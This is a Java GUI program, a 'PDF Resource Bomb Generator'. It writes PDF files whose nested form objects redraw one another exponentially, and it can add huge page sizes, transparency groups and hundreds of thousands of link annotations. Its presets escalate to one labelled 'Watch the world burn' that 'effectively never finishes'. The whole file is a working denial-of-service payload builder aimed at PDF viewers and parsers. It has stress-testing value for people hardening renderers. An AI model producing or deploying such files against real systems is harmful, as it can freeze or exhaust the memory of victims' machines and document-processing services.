// PdfBombGui.java
// build: javac PdfBombGui.java
// run:   java PdfBombGui

import javax.swing.*;
import javax.swing.border.EmptyBorder;
import javax.swing.event.ChangeListener;
import javax.swing.filechooser.FileNameExtensionFilter;
import java.awt.BorderLayout;
import java.awt.Dimension;
import java.awt.FlowLayout;
import java.awt.GridBagConstraints;
import java.awt.GridBagLayout;
import java.awt.Insets;
import java.io.BufferedOutputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.nio.file.StandardCopyOption;
import java.time.OffsetDateTime;
import java.util.ArrayList;
import java.util.Locale;
import java.util.Random;
import java.util.concurrent.CancellationException;

public class PdfBombGui {

    static final int TYPE_OVERDRAW = 0;
    static final int TYPE_GRID     = 1;
    static final int TYPE_FRACTAL  = 2;

    static final long XREF_LIMIT = 9_999_999_999L;
    static final int  LOG_LINES  = 1500;

    static final String[] SIZE_NAMES = {
            "A4 (595 x 842)", "Letter (612 x 792)", "A0 (2384 x 3370)",
            "Poster (10000 x 10000)", "Huge (1e6 x 1e6)",
            "Absurd (1e8 x 1e8)", "Custom"
    };
    static final int[][] SIZE_DIMS = {
            {595, 842}, {612, 792}, {2384, 3370}, {10000, 10000},
            {1000000, 1000000}, {100000000, 100000000}, {0, 0}
    };

    static final String[] PRESET_NAMES = {
            "Custom", "Mild", "Moderate", "Nasty", "Watch the world burn"
    };
    static final String[] PRESET_NOTES = {
            "Manual control over every field.",
            "Opens in about a second. Use it to confirm the file is valid.",
            "A few seconds of fan noise. Roughly 17 million operations.",
            "Minutes and gigabytes of working set. Run it in a VM.",
            "Effectively never finishes. 12^22 operations across 10 pages."
    };

    private final JSpinner depthSpinner   = new JSpinner(new SpinnerNumberModel(14, 1, 40, 1));
    private final JSpinner branchSpinner  = new JSpinner(new SpinnerNumberModel(4, 1, 16, 1));
    private final JSpinner pagesSpinner   = new JSpinner(new SpinnerNumberModel(1, 1, 500, 1));
    private final JSpinner annotsSpinner  = new JSpinner(new SpinnerNumberModel(0, 0, 500000, 1000));
    private final JSpinner widthSpinner   = new JSpinner(new SpinnerNumberModel(595, 1, 2000000000, 100));
    private final JSpinner heightSpinner  = new JSpinner(new SpinnerNumberModel(842, 1, 2000000000, 100));
    private final JComboBox<String> sizeCombo = new JComboBox<>(SIZE_NAMES);
    private final JComboBox<String> typeCombo =
            new JComboBox<>(new String[]{"Overdraw (brutal)", "Tiled grid", "Fractal (visible)"});
    private final JComboBox<String> presetCombo = new JComboBox<>(PRESET_NAMES);
    private final JCheckBox groupCheck    = new JCheckBox("Transparency group per form", true);
    private final JCheckBox sidecarCheck  = new JCheckBox("Save settings sidecar (.txt)", true);
    private final JTextField outField     = new JTextField("bomb.pdf", 28);
    private final JLabel presetNote       = new JLabel(PRESET_NOTES[0]);
    private final JLabel estimateLabel    = new JLabel(" ");
    private final JTextArea logArea       = new JTextArea(9, 56);
    private final JButton generateButton  = new JButton("Generate");

    private boolean applyingPreset = false;
    private volatile boolean generating = false;
    private volatile boolean cancelled = false;

    public static void main(String[] args) {
        try { UIManager.setLookAndFeel(UIManager.getSystemLookAndFeelClassName()); }
        catch (Exception ignored) { }
        SwingUtilities.invokeLater(() -> new PdfBombGui().buildUi());
    }

    private void buildUi() {
        JPanel form = new JPanel(new GridBagLayout());
        form.setBorder(new EmptyBorder(12, 12, 12, 12));
        GridBagConstraints c = new GridBagConstraints();
        c.insets = new Insets(3, 4, 3, 4);
        c.anchor = GridBagConstraints.WEST;
        int row = 0;

        addRow(form, c, row++, "Preset:", presetCombo);
        presetNote.setFont(presetNote.getFont().deriveFont(java.awt.Font.ITALIC));
        presetNote.setForeground(new java.awt.Color(0x55, 0x55, 0x55));
        c.gridx = 1; c.gridy = row++; c.gridwidth = 1;
        form.add(presetNote, c);

        addRow(form, c, row++, "Nesting depth (L):", depthSpinner);
        addRow(form, c, row++, "Copies per level (B):", branchSpinner);
        addRow(form, c, row++, "Pages:", pagesSpinner);
        addRow(form, c, row++, "Annotations per page:", annotsSpinner);
        addRow(form, c, row++, "Page size:", sizeCombo);

        widthSpinner.setEnabled(false);
        heightSpinner.setEnabled(false);
        JPanel dims = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 0));
        dims.add(new JLabel("W:"));
        dims.add(widthSpinner);
        dims.add(new JLabel("H:"));
        dims.add(heightSpinner);
        addRow(form, c, row++, "Custom dims (pt):", dims);

        addRow(form, c, row++, "Bomb style:", typeCombo);
        addRow(form, c, row++, "", groupCheck);

        JPanel fileRow = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 0));
        fileRow.add(outField);
        JButton browse = new JButton("Browse...");
        browse.addActionListener(e -> chooseFile());
        fileRow.add(browse);
        addRow(form, c, row++, "Output file:", fileRow);
        addRow(form, c, row++, "", sidecarCheck);

        c.gridx = 0; c.gridy = row++; c.gridwidth = 2;
        estimateLabel.setFont(estimateLabel.getFont().deriveFont(java.awt.Font.BOLD));
        form.add(estimateLabel, c);

        c.gridy = row++;
        form.add(generateButton, c);

        logArea.setEditable(false);
        logArea.setFont(new java.awt.Font("Monospaced", java.awt.Font.PLAIN, 12));

        JFrame frame = new JFrame("PDF Resource Bomb Generator");
        frame.setDefaultCloseOperation(JFrame.EXIT_ON_CLOSE);
        frame.setLayout(new BorderLayout(0, 8));
        frame.add(form, BorderLayout.NORTH);
        frame.add(new JScrollPane(logArea), BorderLayout.CENTER);
        frame.pack();
        frame.setMinimumSize(new Dimension(660, 640));
        frame.setLocationRelativeTo(null);
        frame.setVisible(true);

        // One code path for "a human touched something".
        Runnable onManual = () -> {
            if (!applyingPreset) presetCombo.setSelectedIndex(0);
            updateEstimate();
        };
        ChangeListener manualChange = e -> onManual.run();
        depthSpinner.addChangeListener(manualChange);
        branchSpinner.addChangeListener(manualChange);
        pagesSpinner.addChangeListener(manualChange);
        annotsSpinner.addChangeListener(manualChange);
        widthSpinner.addChangeListener(manualChange);
        heightSpinner.addChangeListener(manualChange);
        groupCheck.addActionListener(e -> onManual.run());
        typeCombo.addActionListener(e -> onManual.run());

        sizeCombo.addActionListener(e -> {
            if (!applyingPreset) presetCombo.setSelectedIndex(0);
            int idx = sizeCombo.getSelectedIndex();
            boolean custom = idx == SIZE_NAMES.length - 1;
            widthSpinner.setEnabled(custom);
            heightSpinner.setEnabled(custom);
            if (!custom) {
                widthSpinner.setValue(SIZE_DIMS[idx][0]);
                heightSpinner.setValue(SIZE_DIMS[idx][1]);
            }
            updateEstimate();
        });

        presetCombo.addActionListener(e -> applyPreset(presetCombo.getSelectedIndex()));
        generateButton.addActionListener(e -> { if (generating) cancel(); else generate(); });
        updateEstimate();
    }

    private void addRow(JPanel p, GridBagConstraints c, int row, String label, java.awt.Component comp) {
        c.gridx = 0; c.gridy = row; c.gridwidth = 1;
        p.add(new JLabel(label), c);
        c.gridx = 1;
        p.add(comp, c);
    }

    private void applyPreset(int idx) {
        if (idx == 0) { presetNote.setText(PRESET_NOTES[0]); return; }
        presetNote.setText(PRESET_NOTES[idx]);
        applyingPreset = true;
        switch (idx) {
            case 1: fill(8, 3, 1, 0, 0, TYPE_FRACTAL, false); break;
            case 2: fill(12, 4, 1, 5000, 3, TYPE_OVERDRAW, true); break;
            case 3: fill(16, 6, 3, 25000, 4, TYPE_OVERDRAW, true); break;
            case 4: fill(22, 12, 10, 100000, 5, TYPE_OVERDRAW, true); break;
        }
        applyingPreset = false;
        updateEstimate();
    }

    private void fill(int L, int B, int P, int A, int sizeIdx, int type, boolean group) {
        depthSpinner.setValue(L);
        branchSpinner.setValue(B);
        pagesSpinner.setValue(P);
        annotsSpinner.setValue(A);
        typeCombo.setSelectedIndex(type);
        groupCheck.setSelected(group);
        if (sizeIdx >= 0) sizeCombo.setSelectedIndex(sizeIdx);
    }

    private void chooseFile() {
        JFileChooser fc = new JFileChooser();
        fc.setFileFilter(new FileNameExtensionFilter("PDF files", "pdf"));
        fc.setSelectedFile(new java.io.File(System.getProperty("user.home"), "bomb.pdf"));
        if (fc.showSaveDialog(null) == JFileChooser.APPROVE_OPTION)
            outField.setText(fc.getSelectedFile().getAbsolutePath());
    }

    private void updateEstimate() {
        int L = (Integer) depthSpinner.getValue();
        int B = (Integer) branchSpinner.getValue();
        int P = (Integer) pagesSpinner.getValue();
        int A = (Integer) annotsSpinner.getValue();
        double ops = Math.pow(B, L) * P;
        double bytes = P * 90.0 + (double) L * B * 45.0 + (double) P * A * 115.0 + 4096;

        String opText = ops < 1e7 ? String.format(Locale.ROOT, "%,.0f", ops)
                                  : String.format(Locale.ROOT, "%.3g", ops);
        estimateLabel.setText(String.format(Locale.ROOT,
                "draw ops: %s   |   estimated file: %s", opText, human(bytes)));

        java.awt.Color col;
        if (ops < 1e7)       col = new java.awt.Color(0x1B, 0x7A, 0x2E);
        else if (ops < 1e9)  col = new java.awt.Color(0xB8, 0x6A, 0x00);
        else if (ops < 1e12) col = new java.awt.Color(0xC0, 0x1F, 0x1F);
        else                 col = new java.awt.Color(0x7A, 0x00, 0x00);
        estimateLabel.setForeground(col);
    }

    private static String human(double b) {
        if (b < 1024) return String.format(Locale.ROOT, "%.0f B", b);
        if (b < 1024 * 1024) return String.format(Locale.ROOT, "%.1f KB", b / 1024);
        if (b < 1024.0 * 1024 * 1024) return String.format(Locale.ROOT, "%.1f MB", b / (1024 * 1024));
        return String.format(Locale.ROOT, "%.2f GB", b / (1024.0 * 1024 * 1024));
    }

    private void cancel() {
        cancelled = true;
        log("cancelling...");
    }

    private void generate() {
        String raw = outField.getText().trim();
        if (raw.isEmpty()) { log("Pick an output file first."); return; }
        if (!raw.toLowerCase(Locale.ROOT).endsWith(".pdf")) raw = raw + ".pdf";

        Path target = Paths.get(raw).toAbsolutePath();
        Path parent = target.getParent();
        if (parent == null || !Files.isDirectory(parent)) {
            log("Directory does not exist: " + parent);
            return;
        }
        if (Files.exists(target) && JOptionPane.showConfirmDialog(null,
                target.getFileName() + " already exists. Overwrite?",
                "Overwrite", JOptionPane.YES_NO_OPTION) != JOptionPane.YES_OPTION)
            return;

        Params p = new Params();
        p.depth   = (Integer) depthSpinner.getValue();
        p.branch  = (Integer) branchSpinner.getValue();
        p.pages   = (Integer) pagesSpinner.getValue();
        p.annots  = (Integer) annotsSpinner.getValue();
        p.width   = (Integer) widthSpinner.getValue();
        p.height  = (Integer) heightSpinner.getValue();
        p.type    = typeCombo.getSelectedIndex();
        p.styleName = typeCombo.getItemAt(p.type);
        p.group   = groupCheck.isSelected();
        p.outFile = target.toString();
        p.preset  = String.valueOf(presetCombo.getSelectedItem());
        p.saveSidecar = sidecarCheck.isSelected();

        generating = true;
        cancelled = false;
        generateButton.setText("Cancel");
        log("preset: " + p.preset + "  |  depth=" + p.depth
                + " branch=" + p.branch + " pages=" + p.pages + " annots=" + p.annots
                + " media=" + p.width + "x" + p.height);

        new Thread(() -> {
            Path part = target.resolveSibling(target.getFileName() + ".part");
            long written = 0;
            try {
                PdfBombBuilder builder = new PdfBombBuilder(p, () -> cancelled);
                try (OutputStream os = new BufferedOutputStream(Files.newOutputStream(part), 1 << 16)) {
                    builder.build(os);
                }
                written = builder.bytesWritten();
                Files.move(part, target, StandardCopyOption.REPLACE_EXISTING);
                log("wrote " + written + " bytes -> " + target);
                if (written >= XREF_LIMIT)
                    log("WARNING: file exceeds 10 GB; xref offsets overflow the 10-digit field.");
                if (p.saveSidecar) {
                    try {
                        Path side = writeSidecar(target, p, written);
                        log("settings saved -> " + side);
                    } catch (Throwable t) {
                        log("sidecar FAILED: " + t);
                    }
                }
            } catch (CancellationException ce) {
                deleteQuietly(part);
                log("cancelled; partial file removed");
            } catch (Throwable t) {
                deleteQuietly(part);
                log("ERROR: " + t);
            } finally {
                generating = false;
                SwingUtilities.invokeLater(() -> generateButton.setText("Generate"));
            }
        }, "pdf-bomb-worker").start();
    }

    private static void deleteQuietly(Path p) {
        try { Files.deleteIfExists(p); } catch (IOException ignored) { }
    }

    private Path writeSidecar(Path pdfPath, Params p, long pdfBytes) throws IOException {
        String name = pdfPath.getFileName().toString();
        Path side = pdfPath.resolveSibling(name + ".settings.txt");
        String nl = System.lineSeparator();
        double ops = Math.pow(p.branch, p.depth) * p.pages;

        StringBuilder sb = new StringBuilder(1024);
        sb.append("# PDF Resource Bomb - generation record").append(nl);
        sb.append("generated: ").append(OffsetDateTime.now()).append(nl);
        sb.append("tool: PdfBombGui (Java)").append(nl).append(nl);
        sb.append("preset: ").append(p.preset).append(nl);
        sb.append("depth: ").append(p.depth).append(nl);
        sb.append("branch: ").append(p.branch).append(nl);
        sb.append("pages: ").append(p.pages).append(nl);
        sb.append("annotations per page: ").append(p.annots).append(nl);
        sb.append("media box: ").append(p.width).append(" x ").append(p.height).append(" pt").append(nl);
        sb.append("bomb style: ").append(p.styleName).append(nl);
        sb.append("transparency group: ").append(p.group ? "yes" : "no").append(nl).append(nl);
        sb.append(String.format(Locale.ROOT, "estimated draw ops: %.6g", ops)).append(nl);
        sb.append("pdf bytes: ").append(pdfBytes).append(nl);
        sb.append("pdf: ").append(pdfPath).append(nl).append(nl);
        sb.append("replay: pick preset \"").append(p.preset)
          .append("\" in the dropdown, or set the fields above by hand.").append(nl);
        sb.append("open with: ulimit -v 2000000 && timeout 60 xdg-open \"")
          .append(name).append("\"").append(nl);

        Files.writeString(side, sb.toString(), StandardCharsets.UTF_8);
        return side;
    }

    private void log(String msg) {
        SwingUtilities.invokeLater(() -> {
            logArea.append(msg + "\n");
            if (logArea.getLineCount() > LOG_LINES) {
                try { logArea.replaceRange("", 0, logArea.getLineStartOffset(LOG_LINES / 4)); }
                catch (Exception ignored) { }
            }
            logArea.setCaretPosition(logArea.getDocument().getLength());
        });
    }

    // ------------------------------------------------------------------

    static final class Params {
        int depth, branch, pages, annots, width, height, type;
        boolean group, saveSidecar;
        String outFile, preset, styleName;
    }

    static final class PdfBombBuilder {
        private final Params p;
        private final java.util.function.BooleanSupplier cancelFlag;
        private final ArrayList<Long> offsets = new ArrayList<>();
        private final Random rnd = new Random(0xB0B);
        private OutputStream os;
        private long len = 0;

        PdfBombBuilder(Params p, java.util.function.BooleanSupplier cancelFlag) {
            this.p = p;
            this.cancelFlag = cancelFlag;
        }

        long bytesWritten() { return len; }

        private void check() {
            if (cancelFlag.getAsBoolean()) throw new CancellationException();
        }

        private void raw(byte[] b) throws IOException {
            os.write(b);
            len += b.length;
        }

        private void w(String s) throws IOException { raw(s.getBytes(StandardCharsets.ISO_8859_1)); }

        private void wb(int... bytes) throws IOException {
            byte[] b = new byte[bytes.length];
            for (int i = 0; i < bytes.length; i++) b[i] = (byte) bytes[i];
            raw(b);
        }

        private String hexId() { return String.format(Locale.ROOT, "%016x", rnd.nextLong()); }

        private void reserve(int n) { while (offsets.size() <= n) offsets.add(-1L); }

        private void objBegin(int num) throws IOException {
            reserve(num);
            offsets.set(num, len);
            w(num + " 0 obj\n");
        }

        void build(OutputStream out) throws IOException {
            this.os = out;
            wb(0x25, 0x50, 0x44, 0x46, 0x2D, 0x31, 0x2E, 0x37, 0x0A,
               0x25, 0xE2, 0xE3, 0xCF, 0xD3, 0x0A);

            int next = 1;
            int catalog = next++;
            int pagesObj = next++;
            int[] pageObj = new int[p.pages];
            int[] contentObj = new int[p.pages];
            for (int i = 0; i < p.pages; i++) { pageObj[i] = next++; contentObj[i] = next++; }
            int[] chain = new int[p.depth + 1];
            for (int i = 1; i <= p.depth; i++) chain[i] = next++;
            int total = next - 1;
            reserve(total);

            objBegin(catalog);
            w("<< /Type /Catalog /Pages " + pagesObj + " 0 R >>\nendobj\n");

            objBegin(pagesObj);
            w("<< /Type /Pages /Kids [");
            for (int i = 0; i < p.pages; i++) w(pageObj[i] + " 0 R ");
            w("] /Count " + p.pages + " >>\nendobj\n");

            for (int i = 0; i < p.pages; i++) {
                check();
                objBegin(pageObj[i]);
                w("<< /Type /Page /Parent " + pagesObj + " 0 R /MediaBox [0 0 "
                        + p.width + " " + p.height + "] /Resources << /XObject << /X"
                        + p.depth + " " + chain[p.depth] + " 0 R >> >> /Contents "
                        + contentObj[i] + " 0 R");
                if (p.annots > 0) {
                    w(" /Annots [");
                    for (int a = 0; a < p.annots; a++) {
                        if ((a & 0xFFF) == 0) check();
                        double x = rnd.nextDouble() * Math.max(1, p.width - 20);
                        double y = rnd.nextDouble() * Math.max(1, p.height - 20);
                        w(String.format(Locale.ROOT,
                                "<< /Type /Annot /Subtype /Link /Rect [%.1f %.1f %.1f %.1f] "
                                        + "/Border [0 0 0] /A << /S /URI /URI (http://example.invalid/%d) >> >>",
                                x, y, Math.min(x + 8, p.width), Math.min(y + 8, p.height), a));
                    }
                    w("]");
                }
                w(" >>\nendobj\n");
            }

            for (int i = 0; i < p.pages; i++) {
                String body = "/X" + p.depth + " Do\n";
                objBegin(contentObj[i]);
                w("<< /Length " + body.length() + " >>\nstream\n" + body + "endstream\nendobj\n");
            }

            int g = (int) Math.ceil(Math.sqrt(p.branch));
            for (int i = 1; i <= p.depth; i++) {
                check();
                StringBuilder body = new StringBuilder();
                if (i == 1) {
                    body.append("0 0 ").append(p.width).append(' ').append(p.height).append(" re f\n");
                } else {
                    double cellW = (double) p.width / g;
                    double cellH = (double) p.height / g;
                    double scale = p.type == TYPE_FRACTAL ? 0.9 / g : 1.0;
                    for (int k = 0; k < p.branch; k++) {
                        int cx = k % g, cy = k / g;
                        double tx, ty;
                        if (p.type == TYPE_OVERDRAW) { tx = cx * 1000.0; ty = cy * 1000.0; }
                        else { tx = cx * cellW; ty = cy * cellH; }
                        if (p.type == TYPE_FRACTAL) {
                            body.append(String.format(Locale.ROOT, "q %.4f 0 0 %.4f %.2f %.2f cm /X%d Do Q\n",
                                    scale, scale, tx, ty, i - 1));
                        } else {
                            body.append(String.format(Locale.ROOT, "q 1 0 0 1 %.2f %.2f cm /X%d Do Q\n",
                                    tx, ty, i - 1));
                        }
                    }
                }
                byte[] bodyBytes = body.toString().getBytes(StandardCharsets.ISO_8859_1);
                objBegin(chain[i]);
                w("<< /Type /XObject /Subtype /Form /FormType 1 /BBox [0 0 "
                        + p.width + " " + p.height + "] ");
                if (p.group) w("/Group << /S /Transparency /CS /DeviceRGB >> ");
                if (i > 1) w("/Resources << /XObject << /X" + (i - 1) + " " + chain[i - 1] + " 0 R >> >> ");
                w("/Length " + bodyBytes.length + " >>\nstream\n");
                raw(bodyBytes);
                w("\nendstream\nendobj\n");
            }

            long xref = len;
            w("xref\n0 " + (total + 1) + "\n");
            w("0000000000 65535 f \n");
            for (int i = 1; i <= total; i++)
                w(String.format(Locale.ROOT, "%010d %05d n \n", offsets.get(i), 0));
            w("trailer\n<< /Size " + (total + 1) + " /Root " + catalog + " 0 R /ID [<"
                    + hexId() + "><" + hexId() + ">] >>\nstartxref\n" + xref + "\n%%EOF\n");
        }
    }
}